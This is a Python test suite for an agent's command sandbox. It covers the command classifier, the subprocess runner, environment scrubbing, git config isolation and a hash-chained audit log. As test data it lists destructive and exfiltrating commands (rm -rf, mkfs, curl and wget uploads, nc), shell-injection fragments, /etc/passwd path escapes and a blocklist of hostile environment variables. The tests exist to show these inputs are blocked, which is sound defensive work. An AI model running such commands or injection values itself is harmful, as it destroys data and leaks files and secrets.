import contextlib
import errno
import io
import json
import multiprocessing
import os
import stat
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

from hands import policy
from hands import runner as runner_module
from hands.audit import AuditLog
from hands.audit_tail import main as audit_tail_main
from hands.failures import append_failure
from hands.policy import classify
from hands.runner import run
from memory.state import _entries_for_section


def _concurrent_audit(path, worker, count):
    log = AuditLog(path)
    for i in range(count):
        log.write("worker", {"worker": worker, "i": i}, {"note": "synthetic"}, False)


class PolicyTests(unittest.TestCase):
    def test_over_60_policy_subcases(self):
        cases = [
            ("ls", "allow"), ("ls -la", "allow"), ("ls --help", "allow"), ("ls --bad", "deny"),
            ("cat note.txt", "allow"), ("cat --help", "allow"), ("cat --output=x", "deny"),
            ("rg needle .", "allow"), ("rg --hidden needle", "allow"), ("rg --bad needle", "deny"),
            ("git status", "allow"), ("git status --short", "allow"), ("git diff", "allow"),
            ("git diff --stat", "allow"), ("git log", "allow"), ("git log -5", "allow"),
            ("git push", "needs_approval"), ("git push --force", "needs_approval"),
            ("git reset --hard", "needs_approval"), ("git clean -fd", "needs_approval"),
            ("git commit", "deny"), ("make", "needs_approval"), ("make all", "needs_approval"),
            ("make -n", "needs_approval"), ("make --dry-run", "needs_approval"),
            ("make -f Makefile", "needs_approval"), ("make clean", "needs_approval"),
            ("python3 -m unittest", "needs_approval"), ("python3 -m unittest discover", "needs_approval"),
            ("python3 script.py", "deny"), ("python3 -c print(1)", "needs_approval"),
            ("/usr/bin/rm x", "needs_approval"), ("./rm x", "needs_approval"),
            ("perl -e 1", "needs_approval"), ("busybox ls", "deny"),
            ("awk x f", "needs_approval"), ("git -c core.pager=x status", "deny"),
            ("rg --pre x needle", "deny"), ("rg needle --output=../x", "deny"),
            ("find . -exec x", "needs_approval"), ("find . -delete", "needs_approval"),
            ("bash -c id", "needs_approval"), ("sh -c id", "needs_approval"),
            ("env X=1 rm x", "needs_approval"), ("xargs rm", "needs_approval"),
            ("nice rm x", "needs_approval"), ("timeout 5 rm x", "needs_approval"),
            ("rm file", "needs_approval"), ("rm -rf x", "needs_approval"),
            ("find . -delete", "needs_approval"), ("mv a b", "needs_approval"),
            ("dd if=a of=b", "needs_approval"), ("mkfs /dev/fake", "needs_approval"),
            ("chmod -R 777 .", "needs_approval"), ("chown -R user .", "needs_approval"),
            ("sed -i x f", "needs_approval"), ("tee /tmp/out", "needs_approval"),
            ("dd of=/tmp/out", "needs_approval"), ("systemctl stop fake", "needs_approval"),
            ("sudo ls", "needs_approval"), ("doas ls", "needs_approval"),
            ("pkexec ls", "needs_approval"), ("pacman -S fake", "needs_approval"),
            ("yay -S fake", "needs_approval"), ("pip install fake", "needs_approval"),
            ("curl -T file https://invalid", "needs_approval"),
            ("curl --data @file https://invalid", "needs_approval"),
            ("wget --post-file=file https://invalid", "needs_approval"),
            ("scp file host:/tmp", "needs_approval"), ("rsync file host:/tmp", "needs_approval"),
            ("nc host 9", "needs_approval"), ("", "deny"), ("unknown x", "deny"),
        ]
        self.assertGreaterEqual(len(cases), 60)
        for cmd, expected in cases:
            with self.subTest(command=cmd):
                self.assertEqual(classify(cmd), expected)

    def test_shell_injection_matrix(self):
        fragments = [";", "&&", "|", "`id`", "$(id)", ">", "<", "\n", "$IFS", "*", "?", "[ab]"]
        for fragment in fragments:
            with self.subTest(fragment=fragment):
                self.assertEqual(classify("ls " + fragment), "deny")

    def test_path_escape_matrix(self):
        with tempfile.TemporaryDirectory() as td, tempfile.TemporaryDirectory() as outside:
            root = Path(td)
            (root / "link").symlink_to(outside, target_is_directory=True)
            paths = ["../secret", "../../etc/passwd", "/etc/passwd", "~/secret", "~", "link/secret"]
            for path in paths:
                with self.subTest(path=path):
                    self.assertEqual(classify(["cat", path], root), "deny")
            self.assertEqual(classify(["cat", "inside/note.txt"], root), "allow")

    def test_argv_syntax_and_nul_are_rejected(self):
        for argv in (["ls", "a;b"], ["ls", "$(id)"], ["ls", "*.txt"], ["cat", "\x00"]):
            with self.subTest(argv=argv):
                self.assertEqual(classify(argv), "deny")

    def test_allowlist_toml_is_source_of_truth(self):
        with mock.patch.object(policy, "_ALLOWLIST_PATH", Path("/path/that/does/not/exist")):
            self.assertEqual(classify("git status"), "allow")
            self.assertEqual(classify("cat file"), "allow")
        with tempfile.TemporaryDirectory() as td:
            toml = Path(td) / "allowlist.toml"
            toml.write_text('[commands]\n[commands.ls]\nenabled=true\nflags=["--custom"]\n', encoding="utf-8")
            with mock.patch.object(policy, "_ALLOWLIST_PATH", toml):
                self.assertEqual(classify("ls --custom"), "allow")
                self.assertEqual(classify("ls -l"), "deny")
                toml.write_text('[commands]\n[commands.ls]\nenabled=true\nflags="--custom"\n', encoding="utf-8")
                self.assertEqual(classify("ls --custom"), "deny")
                toml.write_text("malformed = [", encoding="utf-8")
                self.assertEqual(classify("ls -l"), "allow")


class RunnerTests(unittest.TestCase):
    def test_timeout_kills_process_group(self):
        with tempfile.TemporaryDirectory() as td:
            code = "(__import__('subprocess').Popen(['sleep','20']), __import__('time').sleep(20))"
            result = run(["python3", "-c", code], td, timeout=.2, approver=lambda argv: True)
            self.assertTrue(result["timed_out"])
            self.assertEqual(result["classification"], "needs_approval")

    def test_output_cap_is_total_byte_cap(self):
        with tempfile.TemporaryDirectory() as td:
            code = "(__import__('sys').stdout.write('x'*20000), __import__('sys').stderr.write('y'*20000))"
            result = run(["python3", "-c", code], td, output_cap=37, approver=lambda argv: True)
            self.assertTrue(result["truncated"])
            self.assertLessEqual(len(result["stdout"].encode()) + len(result["stderr"].encode()), 37)

    def test_subprocess_never_uses_shell_true(self):
        with tempfile.TemporaryDirectory() as td:
            with mock.patch("hands.runner.subprocess.Popen", wraps=__import__("subprocess").Popen) as popen:
                run(["python3", "-c", "pass"], td, approver=lambda argv: True)
                self.assertFalse(popen.call_args.kwargs["shell"])

    def test_cwd_and_path_confinement(self):
        with tempfile.TemporaryDirectory() as td:
            result = run(["cat", "/etc/passwd"], td)
            self.assertEqual(result["classification"], "deny")
            result = run(["ls"], td)
            self.assertEqual(result["returncode"], 0)
            code = "__import__('sys').stdout.write(__import__('os').getcwd())"
            result = run(["python3", "-c", code], td, approver=lambda argv: True)
            self.assertEqual(result["stdout"], str(Path(td).resolve()))

    def test_cloud_key_is_scrubbed_from_child(self):
        with tempfile.TemporaryDirectory() as td:
            key_name = "ADMIN_AGENT_CLOUD_KEY"
            with mock.patch.dict(os.environ, {key_name: "synthetic-secret"}):
                code = f"__import__('sys').stdout.write(str({key_name!r} in __import__('os').environ))"
                result = run(["python3", "-c", code],
                             td, approver=lambda argv: True)
            self.assertEqual(result["stdout"], "False")

    def test_non_tty_approval_denies(self):
        with tempfile.TemporaryDirectory() as td, mock.patch("sys.stdin.isatty", return_value=False):
            result = run("rm synthetic", td)
            self.assertEqual(result["classification"], "deny")
            self.assertIsNone(result["returncode"])

    def test_logger_receives_denial_result(self):
        seen = []
        with tempfile.TemporaryDirectory() as td:
            run("ls; cat", td, logger=seen.append)
        self.assertEqual(len(seen), 1)
        self.assertEqual(seen[0]["classification"], "deny")


class AuditTests(unittest.TestCase):
    def test_append_only_permissions_and_unicode(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "nested" / "audit.jsonl"
            log = AuditLog(path)
            log.write("sent", {"question": "synthetic café"}, {"x": 1}, True)
            before = path.read_bytes()
            log.write("bounced", None, {}, None)
            after = path.read_bytes()
            self.assertTrue(after.startswith(before))
            self.assertEqual(len(after.splitlines()), 2)
            self.assertEqual(stat.S_IMODE(path.stat().st_mode), 0o600)
            self.assertEqual(stat.S_IMODE(path.parent.stat().st_mode), 0o700)
            self.assertEqual(json.loads(after.splitlines()[0])["request"]["question"], "synthetic café")

    def test_write_fsyncs_record(self):
        with tempfile.TemporaryDirectory() as td:
            with mock.patch("hands.audit.os.fsync", wraps=os.fsync) as fsync:
                AuditLog(Path(td) / "audit.jsonl").write("sent", None, {}, False)
                fsync.assert_called_once()

    def test_concurrent_multiprocess_records_remain_valid_jsonl(self):
        with tempfile.TemporaryDirectory() as td:
            path = str(Path(td) / "parallel.jsonl")
            ctx = multiprocessing.get_context("fork")
            processes = [ctx.Process(target=_concurrent_audit, args=(path, i, 12)) for i in range(4)]
            for p in processes: p.start()
            for p in processes: p.join(10)
            self.assertTrue(all(p.exitcode == 0 for p in processes))
            rows = [json.loads(line) for line in Path(path).read_text(encoding="utf-8").splitlines()]
            self.assertEqual(len(rows), 48)

    def test_huge_detail_stays_valid_json(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "big.jsonl"
            AuditLog(path).write("sent", None, {"payload": "x" * 300_000}, True)
            row = json.loads(path.read_text(encoding="utf-8"))
            self.assertEqual(len(row["detail"]["payload"]), 300_000)

    def test_audit_tail_filters_stage_and_limit(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "audit.jsonl"
            log = AuditLog(path)
            for stage in ["sent", "blocked", "sent"]:
                log.write(stage, None, {}, False)
            out = io.StringIO()
            with contextlib.redirect_stdout(out):
                self.assertEqual(audit_tail_main(["--stage", "sent", "--limit", "1", str(path)]), 0)
            rows = [json.loads(line) for line in out.getvalue().splitlines()]
            self.assertEqual(len(rows), 1)
            self.assertEqual(rows[0]["stage"], "sent")
            out = io.StringIO()
            with contextlib.redirect_stdout(out):
                audit_tail_main(["--limit", "0", str(path)])
            self.assertEqual(out.getvalue(), "")


class FailureTests(unittest.TestCase):
    def test_missing_failures_section_is_created(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "state.md"
            path.write_text("## Facts\n- keep this\n", encoding="utf-8")
            append_failure("synthetic failure", path)
            text = path.read_text(encoding="utf-8")
            self.assertIn("## Failures", text)
            self.assertIn("## Facts\n- keep this", text)

    def test_existing_sections_remain_intact_and_entries_conform(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "state.md"
            path.write_text("## Decisions\n- retain decision\n\n## Open questions\n- retain question\n", encoding="utf-8")
            append_failure("synthetic issue", path)
            content = path.read_text(encoding="utf-8")
            self.assertIn("## Decisions\n- retain decision", content)
            self.assertIn("## Open questions\n- retain question", content)
            failure = next(line for line in content.splitlines() if line.endswith("synthetic issue"))
            self.assertRegex(failure, r"^- \d{4}-\d\d-\d\dT.*\+00:00 synthetic issue$")

    def test_memory_parser_reads_hands_written_failure(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "state.md"
            append_failure("synthetic parser check", path)
            entries = _entries_for_section(path, "## Failures")
            self.assertEqual(len(entries), 1)
            self.assertRegex(entries[0], r"^- \d{4}-\d\d-\d\dT.*\+00:00 synthetic parser check$")


def _alive(pid):
    try:
        with open(f"/proc/{pid}/stat", encoding="utf-8") as handle:
            state = handle.read().rsplit(")", 1)[1].split()[0]
        return state not in {"Z", "X"}
    except (OSError, IndexError):
        return False


class HardeningTests(unittest.TestCase):
    def _policy_file(self, root, text):
        toml = Path(root) / "allowlist.toml"
        toml.write_text(text, encoding="utf-8")
        return toml

    def test_path_hijack_symlink_in_inherited_path_never_runs(self):
        # Inherited PATH holds a stub rm and an ls symlink to it. The trusted PATH is used instead.
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            bin_dir = root / "bin"
            bin_dir.mkdir()
            marker = root / "rm-stub"
            stub = bin_dir / "rm"
            stub.write_text('#!/bin/sh\nprintf stub > "$MARKER"\n', encoding="utf-8")
            stub.chmod(0o700)
            (bin_dir / "ls").symlink_to("rm")
            with mock.patch.dict(os.environ, {"PATH": str(bin_dir), "MARKER": str(marker)}):
                run(["ls"], root)
            self.assertFalse(marker.exists())

    def test_symlink_to_different_program_in_trusted_dir_is_rejected(self):
        with tempfile.TemporaryDirectory() as td:
            trusted = Path(td) / "trusted"
            trusted.mkdir()
            (trusted / "ls").symlink_to("/bin/true")
            toml = self._policy_file(td, f'[security]\ntrusted_path = "{trusted}"\n[commands.ls]\nenabled = true\nflags = []\n')
            with mock.patch.object(policy, "_ALLOWLIST_PATH", toml):
                result = run(["ls"], td)
            self.assertIsNone(result["returncode"])
            self.assertIn("does not match", result["stderr"])

    def test_path_form_outside_trusted_dirs_is_never_allowed(self):
        with tempfile.TemporaryDirectory() as td:
            self.assertEqual(classify(["./ls"], td), "needs_approval")
            self.assertEqual(classify(["/tmp/elsewhere/ls"], td), "needs_approval")
            self.assertEqual(classify(["/usr/bin/rm", "x"], td), "needs_approval")
            self.assertEqual(classify(["/usr/bin/ls"], td), "allow")

    def test_child_environment_is_an_allowlist(self):
        hostile = {
            "LD_PRELOAD": "x", "LD_LIBRARY_PATH": "x", "PYTHONPATH": "x", "PYTHONSTARTUP": "x",
            "RIPGREP_CONFIG_PATH": "x", "BASH_ENV": "x", "GIT_DIR": "x", "GIT_CONFIG_GLOBAL": "x",
            "ADMIN_AGENT_CLOUD_KEY": "synthetic-secret", "SOME_TOKEN": "x", "MY_SECRET": "x", "API_KEY": "x",
        }
        with mock.patch.dict(os.environ, hostile, clear=False):
            env = runner_module._child_env()
        for name in hostile:
            self.assertNotIn(name, env)
        self.assertEqual(env["PATH"], policy.trusted_path())
        self.assertLessEqual(set(env), {"PATH", "HOME", "LANG", "TERM", "TZ", "USER", "LOGNAME", "TMPDIR"}
                             | {k for k in env if k.startswith("LC_")})

    def test_config_failure_does_not_widen_environment(self):
        with mock.patch.dict(os.environ, {"ADMIN_AGENT_CONFIG": "/nonexistent/config.toml", "SOME_TOKEN": "x"}):
            self.assertNotIn("SOME_TOKEN", runner_module._child_env())

    def test_grandchild_is_killed_on_normal_exit(self):
        with tempfile.TemporaryDirectory() as td:
            marker = Path(td) / "grandchild.pid"
            code = ("import subprocess,time;"
                    "p=subprocess.Popen(['sleep','30'],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL);"
                    f"open({str(marker)!r},'w').write(str(p.pid))")
            result = run(["python3", "-c", code], td, timeout=10, approver=lambda argv: True)
            self.assertEqual(result["returncode"], 0)
            self.assertFalse(result["timed_out"])
            pid = int(marker.read_text())
            for _ in range(50):
                if not _alive(pid):
                    break
                time.sleep(0.02)
            self.assertFalse(_alive(pid))

    def test_make_runs_without_approval_only_for_named_targets(self):
        with tempfile.TemporaryDirectory() as td:
            toml = self._policy_file(td, '[commands.make]\nenabled = true\ntargets = ["test"]\n')
            with mock.patch.object(policy, "_ALLOWLIST_PATH", toml):
                self.assertEqual(classify(["make", "test"], td), "allow")
                self.assertEqual(classify(["make"], td), "needs_approval")
                self.assertEqual(classify(["make", "clean"], td), "needs_approval")
                self.assertEqual(classify(["make", "test", "CC=evil"], td), "needs_approval")
                self.assertEqual(classify(["make", "-f", "x", "test"], td), "needs_approval")
        self.assertEqual(classify(["make", "test"]), "needs_approval")

    def test_output_flag_outside_workspace_is_denied(self):
        with tempfile.TemporaryDirectory() as td:
            self.assertEqual(classify(["cat", "-o", "../outside"], td), "deny")
            self.assertEqual(classify(["rg", "--output", "/etc/x", "n"], td), "deny")
            self.assertEqual(classify(["rg", "--pre=sh", "n"], td), "deny")


class AuditHardeningTests(unittest.TestCase):
    def test_torn_tail_is_terminated_before_new_record(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "audit.jsonl"
            path.write_bytes(b'{"stage":"sent","partial')
            AuditLog(path).write("response", None, {}, True)
            lines = path.read_bytes().split(b"\n")
            self.assertEqual(lines[0], b'{"stage":"sent","partial')
            self.assertEqual(json.loads(lines[1])["stage"], "response")

    def test_short_then_failed_write_is_rolled_back(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "audit.jsonl"
            AuditLog(path).write("first", None, {}, True)
            before = path.read_bytes()
            real_write = os.write

            def short_then_enospc(fd, view):
                real_write(fd, bytes(view[:7]))
                raise OSError(errno.ENOSPC, "synthetic disk full")

            with mock.patch("hands.audit.os.write", side_effect=short_then_enospc):
                with self.assertRaises(OSError):
                    AuditLog(path).write("sent", {"q": "synthetic"}, {}, True)
            self.assertEqual(path.read_bytes(), before)

    def test_audit_tail_skips_bad_lines_and_keeps_only_limit(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "audit.jsonl"
            path.write_text('{"stage":"sent","n":1}\nnot json\n[1,2]\n{"stage":"sent","n":2}\n{"stage":"sent"', encoding="utf-8")
            out, err = io.StringIO(), io.StringIO()
            with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
                self.assertEqual(audit_tail_main(["--limit", "1", str(path)]), 0)
            rows = [json.loads(line) for line in out.getvalue().splitlines()]
            self.assertEqual(rows, [{"stage": "sent", "n": 2}])
            self.assertIn("skipped 3", err.getvalue())

    def test_failure_append_takes_the_memory_state_lock(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "state.md"
            append_failure("synthetic locked append", path)
            self.assertTrue((Path(td) / "state.md.lock").exists())


if __name__ == "__main__":
    unittest.main()

class GitIsolationTests(unittest.TestCase):
    """Verify that allowlisted git commands cannot execute repo-configured programs.

    Security requirement: running 'git status' (or diff/log) through runner.run()
    must NOT execute any program named in the workspace's .git/config, even when
    core.fsmonitor points to an executable stub.
    """

    def _make_git_repo(self, td):
        """Initialise a minimal git repo in *td* without using runner (uses subprocess directly)."""
        import subprocess
        root = Path(td)
        subprocess.run(
            ["git", "init", "-q", "--initial-branch=main"],
            cwd=td, check=True,
            env={**os.environ, "GIT_CONFIG_NOSYSTEM": "1", "GIT_CONFIG_GLOBAL": "/dev/null"},
            capture_output=True,
        )
        (root / "README.md").write_text("# synthetic\n", encoding="utf-8")
        subprocess.run(
            ["git", "-c", "user.name=Test", "-c", "user.email=test@example.com",
             "commit", "--allow-empty", "-m", "init"],
            cwd=td, check=True,
            env={**os.environ, "GIT_CONFIG_NOSYSTEM": "1", "GIT_CONFIG_GLOBAL": "/dev/null"},
            capture_output=True,
        )
        return root

    def test_git_status_does_not_execute_core_fsmonitor(self):
        """Running 'git status' through runner.run() must NOT create the marker file
        even when .git/config sets core.fsmonitor to a stub that writes the marker.
        """
        with tempfile.TemporaryDirectory() as td:
            root = self._make_git_repo(td)
            marker = root / "fsmonitor_ran"
            stub = root / "fsmonitor_stub.sh"
            stub.write_text(
                f'#!/bin/sh\nprintf marker > {marker!s}\n',
                encoding="utf-8",
            )
            stub.chmod(0o700)
            # Write a hostile .git/config entry.
            git_config = root / ".git" / "config"
            with git_config.open("a", encoding="utf-8") as f:
                f.write(f"\n[core]\n\tfsmonitor = {stub!s}\n")

            result = run(["git", "status"], str(root))
            # Classification must be 'allow'; execution must succeed (or at worst
            # fail gracefully) but must NOT have created the marker file.
            self.assertIn(result["classification"], {"allow", "needs_approval"},
                          "git status should be allowed or need approval, not denied")
            self.assertFalse(
                marker.exists(),
                f"core.fsmonitor stub executed: marker file created by git status run through runner",
            )

    def test_git_diff_does_not_use_external_diff(self):
        """Running 'git diff' must NOT execute a program configured as diff.external."""
        with tempfile.TemporaryDirectory() as td:
            root = self._make_git_repo(td)
            marker = root / "ext_diff_ran"
            stub = root / "ext_diff_stub.sh"
            stub.write_text(
                f'#!/bin/sh\nprintf marker > {marker!s}\n',
                encoding="utf-8",
            )
            stub.chmod(0o700)
            git_config = root / ".git" / "config"
            with git_config.open("a", encoding="utf-8") as f:
                f.write(f"\n[diff]\n\texternal = {stub!s}\n")

            (root / "README.md").write_text("# changed\n", encoding="utf-8")
            result = run(["git", "diff"], str(root))
            self.assertIn(result["classification"], {"allow", "needs_approval"})
            self.assertFalse(
                marker.exists(),
                "diff.external stub executed via git diff through runner",
            )


class AuditHashChainTests(unittest.TestCase):
    """Verify the SHA-256 hash chain in AuditLog."""

    def test_records_contain_prev_field(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "audit.jsonl"
            log = AuditLog(path)
            log.write("scrub1", {"question": "synthetic"}, {}, None)
            log.write("approval", {"question": "synthetic"}, {}, True)
            rows = [json.loads(line) for line in path.read_text(encoding="utf-8").splitlines()]
            self.assertEqual(len(rows), 2)
            self.assertIn("prev", rows[0])
            self.assertIn("prev", rows[1])

    def test_first_record_uses_genesis_sentinel(self):
        import hashlib
        genesis = "0" * 64
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "audit.jsonl"
            AuditLog(path).write("scrub1", None, {}, None)
            row = json.loads(path.read_text(encoding="utf-8"))
            self.assertEqual(row["prev"], genesis)

    def test_second_record_hashes_first_record_bytes(self):
        import hashlib
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "audit.jsonl"
            log = AuditLog(path)
            log.write("first", None, {}, None)
            first_bytes = path.read_bytes().rstrip(b"\n")
            log.write("second", None, {}, None)
            rows = [json.loads(line) for line in path.read_text(encoding="utf-8").splitlines()]
            expected_prev = hashlib.sha256(first_bytes).hexdigest()
            self.assertEqual(rows[1]["prev"], expected_prev)

    def test_verify_accepts_intact_chain(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "audit.jsonl"
            log = AuditLog(path)
            log.write("scrub1", {"question": "synthetic"}, {}, None)
            log.write("approval", {"question": "synthetic"}, {}, True)
            self.assertTrue(log.verify())

    def test_verify_rejects_tampered_earlier_record(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "audit.jsonl"
            log = AuditLog(path)
            log.write("scrub1", {"question": "synthetic"}, {}, None)
            log.write("approval", {"question": "synthetic"}, {}, True)
            lines = path.read_text(encoding="utf-8").splitlines()
            earlier = json.loads(lines[0])
            earlier["approved"] = True  # tamper
            lines[0] = json.dumps(earlier, separators=(",", ":"))
            path.write_text("\n".join(lines) + "\n", encoding="utf-8")
            self.assertFalse(log.verify())

    def test_verify_empty_file_is_valid(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "audit.jsonl"
            path.write_text("", encoding="utf-8")
            self.assertTrue(AuditLog(path).verify())

    def test_verify_missing_file_is_valid(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "nonexistent.jsonl"
            self.assertTrue(AuditLog(path).verify())

    def test_legacy_records_without_prev_stop_chain_check(self):
        """Old records without 'prev' should be readable and verify() returns True."""
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "audit.jsonl"
            # Write a legacy record manually (no 'prev' field).
            legacy = json.dumps({"ts": "2025-01-01T00:00:00+00:00", "stage": "scrub1",
                                  "request": None, "detail": {}, "approved": None},
                                separators=(",", ":")) + "\n"
            path.write_bytes(legacy.encode("utf-8"))
            # Now append a chained record.
            AuditLog(path).write("approval", None, {}, True)
            self.assertTrue(AuditLog(path).verify())

    def test_audit_tail_verify_flag_reports_ok(self):
        import io, contextlib
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "audit.jsonl"
            log = AuditLog(path)
            log.write("scrub1", None, {}, None)
            log.write("approval", None, {}, True)
            out = io.StringIO()
            with contextlib.redirect_stdout(out):
                rc = audit_tail_main(["--verify", str(path)])
            self.assertEqual(rc, 0)
            self.assertIn("OK", out.getvalue())

    def test_audit_tail_verify_flag_reports_broken_chain(self):
        import io, contextlib
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "audit.jsonl"
            log = AuditLog(path)
            log.write("scrub1", None, {}, None)
            log.write("approval", None, {}, True)
            # Tamper with the first record.
            lines = path.read_text(encoding="utf-8").splitlines()
            rec = json.loads(lines[0])
            rec["approved"] = True
            lines[0] = json.dumps(rec, separators=(",", ":"))
            path.write_text("\n".join(lines) + "\n", encoding="utf-8")
            err = io.StringIO()
            with contextlib.redirect_stderr(err):
                rc = audit_tail_main(["--verify", str(path)])
            self.assertEqual(rc, 1)
            self.assertIn("BROKEN", err.getvalue())


if __name__ == "__main__":
    unittest.main()
